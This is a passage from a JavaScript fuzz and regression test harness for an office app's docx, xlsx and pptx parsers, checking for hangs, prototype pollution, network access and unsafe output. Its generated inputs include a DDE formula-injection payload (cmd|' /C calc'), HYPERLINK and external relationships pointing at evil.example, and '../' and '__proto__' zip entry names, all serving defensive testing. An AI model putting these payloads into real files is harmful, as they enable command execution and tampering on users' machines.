    "'", "=", "/", "&#x41;", "\x00", "é", "<w:tbl>", "</w:tbl>"];
  for (let i = 0; i < N(250); i++) {
    let s = "";
    for (let t = 0, n = 5 + ri(120); t < n; t++) s += pick(tokens);
    add(app, "xml-soup", zip(withPart(app, base.main, s)));
  }
  // random zip packages
  for (let i = 0; i < N(200); i++) {
    const entries = [];
    for (let e = 0, n = ri(8); e < n; e++)
      entries.push({ name: pick([base.main, base.rels, "x.xml", "../x",
          "__proto__", "word/document.xml", "xl/workbook.xml",
          "ppt/presentation.xml", "a".repeat(ri(200))]),
        data: Buffer.from(Array.from({ length: ri(300) }, () => ri(256))),
        method: pick([0, 8, 12, 99]) });
    add(app, "random-zip", zip(entries));
  }
  // random bytes
  for (let i = 0; i < N(100); i++)
    add(app, "random-bytes",
      Buffer.from(Array.from({ length: ri(2000) }, () => ri(256))));
}
// cross-format: each base fed to the other parsers
for (const app of ["docx", "xlsx", "pptx"])
  for (const other of ["docx", "xlsx", "pptx"])
    if (app !== other)
      add(app, `cross-format-${other}`, zip(BASES[other].parts()), "error");

/* ---- app-specific absurd counts / regression cases ---- */
// docx: unclosed-tag quadratic, huge rels attrs, many paragraphs
add("docx", "regress-unclosed-p", zip(withPart("docx", "word/document.xml",
  "<w:document>" + "<w:p><w:r><w:t>x".repeat(8000))), "error", { timeout: 10000 });
add("docx", "regress-unclosed-tbl", zip(withPart("docx", "word/document.xml",
  "<w:document>" + "<w:tbl><w:tr><w:tc>".repeat(8000))), "error", { timeout: 10000 });
add("docx", "regress-unclosed-r-in-p", zip(withPart("docx", "word/document.xml",
  "<w:document><w:p>" + "<w:r><w:t>x".repeat(8000) + "</w:p>")), "error", { timeout: 10000 });
add("docx", "regress-rels-huge-attr", zip(withPart("docx",
  "word/_rels/document.xml.rels",
  `<Relationships>${(`<Relationship Id="rId1" Type="t" Target="${"y".repeat(10000)}"/>`).repeat(200)}</Relationships>`)),
  "either", { timeout: 10000 });
add("docx", "many-paragraphs", zip(withPart("docx", "word/document.xml",
  "<w:document>" + "<w:p><w:r><w:t>x</w:t></w:r></w:p>".repeat(20000))),
  "ok", { timeout: 10000 });
add("docx", "many-rels", zip(withPart("docx", "word/_rels/document.xml.rels",
  `<Relationships>${Array.from({ length: 20000 }, (_, i) =>
    `<Relationship Id="rId${i}" Type="${REL}hyperlink" Target="https://example.com/${i}" TargetMode="External"/>`).join("")}</Relationships>`)),
  "either", { timeout: 10000 });
add("docx", "external-image", zip(docxParts().map(p =>
  p.name === "word/document.xml"
    ? { ...p, data: `<w:document xmlns:w="urn:w" xmlns:r="urn:r" xmlns:a="urn:a"><w:p><w:r><w:drawing><a:blip r:link="rId9"/></w:drawing></w:r></w:p></w:document>` }
    : p.name === "word/_rels/document.xml.rels"
    ? { ...p, data: `<Relationships><Relationship Id="rId9" Type="${REL}image" Target="https://evil.example/x.png" TargetMode="External"/></Relationships>` }
    : p)), "ok", { note: true });
// xlsx: unclosed cells, shared-string cap, many cells/cond/fonts/sheets
add("xlsx", "regress-unclosed-c", zip(withPart("xlsx", "xl/worksheets/sheet1.xml",
  "<worksheet><sheetData>" + '<c r="A1"><v>1'.repeat(8000))), "error", { timeout: 10000 });
add("xlsx", "regress-shared-over-cap", zip(withPart("xlsx", "xl/sharedStrings.xml",
  "<sst>" + "<si><t>x</t></si>".repeat(150000) + "</sst>")), "error", { timeout: 10000 });
add("xlsx", "many-cells", zip(withPart("xlsx", "xl/worksheets/sheet1.xml",
  "<worksheet><sheetData>" + '<c r="ZZ99999"><v>1</v></c>'.repeat(50000) +
  "</sheetData></worksheet>")), "ok", { timeout: 10000 });
add("xlsx", "many-cond", zip(withPart("xlsx", "xl/worksheets/sheet1.xml",
  "<worksheet>" + '<conditionalFormatting sqref="A1"><cfRule type="cellIs" operator="greaterThan" priority="1"><formula>1</formula></cfRule></conditionalFormatting>'.repeat(10000) + "</worksheet>")),
  "ok", { timeout: 10000 });
add("xlsx", "many-fonts", zip(withPart("xlsx", "xl/styles.xml",
  "<styleSheet><fonts>" + '<font><b/><sz val="11"/><name val="Calibri"/></font>'.repeat(20000) + "</fonts></styleSheet>")),
  "error", { timeout: 10000 });
add("xlsx", "many-sheets", zip(withPart("xlsx", "xl/workbook.xml",
  `<workbook><sheets>${'<sheet name="S"/>'.repeat(5000)}</sheets></workbook>`)),
  "either", { timeout: 10000 });
add("xlsx", "absurd-cell-refs", zip(withPart("xlsx", "xl/worksheets/sheet1.xml",
  `<worksheet><sheetData>${["A0", "ZZZZ999999999", "A999999999999999999", "$A$1", "a1", "A1:B2", ""].map(r => `<c r="${r}"><v>1</v></c>`).join("")}</sheetData></worksheet>`)));
add("xlsx", "formula-injection", zip(withPart("xlsx", "xl/worksheets/sheet1.xml",
  `<worksheet><sheetData><c r="A1"><f>HYPERLINK("https://evil.example","x")</f><v>x</v></c><c r="A2"><f>cmd|' /C calc'!A0</f></c></sheetData></worksheet>`)));
// pptx: mismatched closes, deep nesting, many shapes/slides/rels
add("pptx", "regress-mismatched-closes", zip(withPart("pptx", "ppt/slides/slide1.xml",
  "<p:sld>" + "<a>".repeat(30000) + "</b>".repeat(30000) + "</p:sld>")),
  "either", { timeout: 10000 });
add("pptx", "regress-deep-nesting", zip(withPart("pptx", "ppt/slides/slide1.xml",
  "<p:sld>" + "<p:grpSp>".repeat(5000) + "</p:grpSp>".repeat(5000) + "</p:sld>")),
  "either", { timeout: 10000 });
add("pptx", "many-shapes", zip(withPart("pptx", "ppt/slides/slide1.xml",
  `<p:sld xmlns:p="urn:p" xmlns:a="urn:a"><p:cSld><p:spTree>${'<p:sp><p:nvSpPr><p:cNvPr id="2" name="x"/></p:nvSpPr><p:spPr><a:prstGeom prst="rect"/></p:spPr><p:txBody><a:p><a:r><a:t>hi</a:t></a:r></a:p></p:txBody></p:sp>'.repeat(5000)}</p:spTree></p:cSld></p:sld>`)),
  "ok", { timeout: 10000, note: true });
add("pptx", "many-sldids", zip(withPart("pptx", "ppt/presentation.xml",
  `<p:presentation xmlns:p="urn:p" xmlns:r="urn:r"><p:sldIdLst>${'<p:sldId id="256" r:id="rId2"/>'.repeat(5000)}</p:sldIdLst></p:presentation>`)),
  "either", { timeout: 10000 });
add("pptx", "external-slide-rel", zip(withPart("pptx",
  "ppt/_rels/presentation.xml.rels",
  `<Relationships><Relationship Id="rId2" Type="${REL}slide" Target="https://evil.example/slide1.xml" TargetMode="External"/></Relationships>`)),
  "error");

/* ---- runner: worker pool, hard timeout per case ---- */
function assertCase(c, r) {
  const problems = [];
  if (r.timeout) problems.push(`TIMEOUT >${c.timeout}ms (hang)`);
  if (/^regress-/.test(c.family) && r.ms > 4000)
    problems.push(`regression case too slow: ${r.ms}ms > 4000ms budget`);
  if (c.maxMs && r.ms > c.maxMs)
    problems.push(`too slow: ${r.ms}ms > ${c.maxMs}ms budget`);
  if (r.net) problems.push(`network touched x${r.net}`);
  if (r.unhandled) problems.push(`unhandled rejection x${r.unhandled}`);
  if (r.polluted) problems.push("prototype pollution");
  if (r.status === "error") {
    if (!r.error || !r.error.trim()) problems.push("empty error message");
    if (r.error && r.error.length > 1000)
      problems.push(`error message ${r.error.length} chars (unbounded)`);
    if (c.expect === "ok") problems.push(`expected ok, got error: ${r.error}`);
  } else if (r.status === "ok") {
    if (!r.shape) problems.push("success with wrong shape");
    if (c.expect === "error")
      problems.push(`expected error, got ok (out=${r.outSize} notes=${r.notes} ${r.sample || ""})`);
    if (c.note && !r.notes) problems.push("expected a note/skip record, got none");
    if (r.badUrl) problems.push("unsafe URL in generated HTML");
    if (c.app === "docx" && r.outSize > 16 * 1024 * 1024)
      problems.push(`html output ${r.outSize} chars over cap`);
    if (c.app === "xlsx" && (r.sheets > 64 || r.maxCellText > 32767))
      problems.push(`xlsx bounds exceeded sheets=${r.sheets} cellText=${r.maxCellText}`);
    if (c.app === "pptx" && (r.sheets > 500 || r.maxPerSlide > 1000))
      problems.push(`pptx bounds exceeded slides=${r.sheets} perSlide=${r.maxPerSlide}`);
    if (c.maxOut && r.outSize > c.maxOut)
      problems.push(`output ${r.outSize} > ${c.maxOut}`);
    if (c.forbid && r.sample && r.sample.includes(c.forbid))
      problems.push(`forbidden content in output: ${c.forbid}`);
  }
  return problems;
}

async function runAll() {
  // copy identity: office == apps == mobile for the three apps
  let copyFailures = 0;
  for (const f of ["richtext-editor", "sheet", "slides"]) {
    const office = readFileSync(join(root, `office/${f}.html`), "utf8");
    for (const copy of [`apps/${f}.html`,
        `mobile-apps/lena-office/www/content/${f}.html`]) {
      if (readFileSync(join(root, copy), "utf8") !== office) {
        console.log(`FAIL copy-identity ${f}: office != ${copy}`);
        copyFailures++;
      }
    }
  }
  const failures = [];
  const byFamily = new Map();
  let done = 0;
  const queue = [...cases];
  const POOL = 2;   // VM has ~1.5 CPUs; more workers only add contention
  async function workerLoop() {
    let worker;
    const spawn = () => new Promise(resolve => {
      worker = new Worker(fileURLToPath(import.meta.url));
      worker.once("message", () => resolve());   // {ready:true} after app load
    });
    await spawn();
    while (queue.length) {
      const c = queue.shift();
      const result = await new Promise(resolve => {
        const timer = setTimeout(async () => {
          worker.removeAllListeners("message");
          await worker.terminate();
          await spawn();
          resolve({ id: c.id, status: "timeout", timeout: true, net: 0 });
        }, c.timeout);
        worker.once("message", r => { clearTimeout(timer); resolve(r); });
        worker.postMessage({ id: c.id, app: c.app,
          bytes: new Uint8Array(c.bytes) });
      });
      done++;
      const fam = `${c.app}/${c.family}`;
      byFamily.set(fam, (byFamily.get(fam) || 0) + 1);
      const problems = assertCase(c, result);
      if (problems.length) {
        failures.push({ id: c.id, problems, ms: result.ms,
          status: result.status, error: result.error });
        if (process.env.FUZZ_DUMP) {
          mkdirSync(process.env.FUZZ_DUMP, { recursive: true });
          writeFileSync(join(process.env.FUZZ_DUMP,
            c.id.replaceAll("/", "_") + ".bin"), c.bytes);
        }
      }
      if (done % 1000 === 0)
        console.log(`... ${done}/${cases.length} cases, ${failures.length} failures so far`);
    }
    await worker.terminate();
  }
  const t0 = Date.now();
  await Promise.all(Array.from({ length: POOL }, workerLoop));
  const secs = ((Date.now() - t0) / 1000).toFixed(1);
  console.log(`\nOOXML fuzz: ${cases.length} cases (seed 0x${SEED.toString(16)}` +
    `${QUICK ? ", quick" : ""}) in ${secs}s, ${byFamily.size} app/family groups`);
  const perApp = {};
  for (const c of cases) perApp[c.app] = (perApp[c.app] || 0) + 1;
  console.log("per app:", JSON.stringify(perApp));
  if (failures.length) {
    console.log(`\n${failures.length} FAILURES:`);
    for (const f of failures.slice(0, 80))
      console.log(`FAIL ${f.id} [${f.status}${f.ms != null ? " " + f.ms + "ms" : ""}] ${f.problems.join("; ")}`);
    if (failures.length > 80) console.log(`... and ${failures.length - 80} more`);
  }
  const totalFail = failures.length + copyFailures;
  console.log(totalFail ? `${totalFail} FAILURES (${cases.length} cases)`
                        : `ALL ${cases.length} PASS`);
  process.exit(totalFail ? 1 : 0);
}
runAll();
}
